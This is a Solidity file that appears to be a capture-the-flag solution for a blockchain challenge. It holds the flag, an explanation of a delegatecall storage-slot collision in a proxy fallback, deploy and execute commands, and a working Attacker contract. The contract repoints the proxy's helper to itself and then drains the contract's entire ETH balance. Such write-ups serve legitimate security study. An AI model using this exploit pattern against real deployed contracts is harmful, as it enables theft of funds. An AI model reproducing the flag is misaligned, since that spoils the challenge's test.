// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

// PP Farming 2 — SekaiCTF 2026, Blockchain 500 pts
// Flag: SEKAI{pr0xie5_4r3_h4rD_2_3t4k3}
//
// Bug: PerformancePointATM.fallback() delegatecalls performancePointHelper (slot 1) for any
// selector except processWithdrawal. PerformancePointHelper.setATM writes its own slot 1 (atm).
// In delegatecall context that is ATM's slot 1 = performancePointHelper. So calling setATM(X)
// THROUGH the ATM fallback repoints performancePointHelper to X. A subsequent fallback call
// then delegatecalls X in the ATM's storage/balance context.
//
// Deploy:
//   forge create Attacker \
//     --constructor-args <PLAYER_ADDRESS> \
//     --rpc-url <RPC_URL> \
//     --private-key <PLAYER_PRIVATE_KEY>
//
// Execute (replace <ATTACKER> and <ATM> with actual addresses):
//   cast send <ATTACKER> "pwn(address)" <ATM> \
//     --rpc-url <RPC_URL> \
//     --private-key <PLAYER_PRIVATE_KEY>
//
// Verify:
//   cast call <ATM> "isSolved()" --rpc-url <RPC_URL>
//   # returns 0x0000...0001

interface IATM {
    function setATM(address) external;
    function drain() external;
    function isSolved() external view returns (bool);
}

contract Attacker {
    // immutable: baked into bytecode, not storage.
    // In delegatecall context the EVM reads code, not the caller's storage slots,
    // so this survives the storage context switch and always holds the player address.
    address public immutable recipient;

    constructor(address _r) {
        recipient = _r;
    }

    // Invoked via delegatecall in ATM's context:
    //   address(this)         == ATM contract address
    //   address(this).balance == ATM's ETH balance (10 ether at start)
    function drain() external {
        (bool ok,) = recipient.call{value: address(this).balance}("");
        require(ok, "drain send failed");
    }

    function pwn(address atm) external {
        // Step 1: setATM(this) on the ATM — no such function → fallback()
        //   → delegatecall(helper, setATM(this)) in ATM storage context
        //   → helper.setATM writes slot 1 → overwrites ATM.performancePointHelper = address(this)
        IATM(atm).setATM(address(this));

        // Step 2: drain() on the ATM — no such function → fallback()
        //   → delegatecall(address(this), drain()) in ATM storage/balance context
        //   → sends all ATM ETH to immutable recipient
        IATM(atm).drain();
    }
}
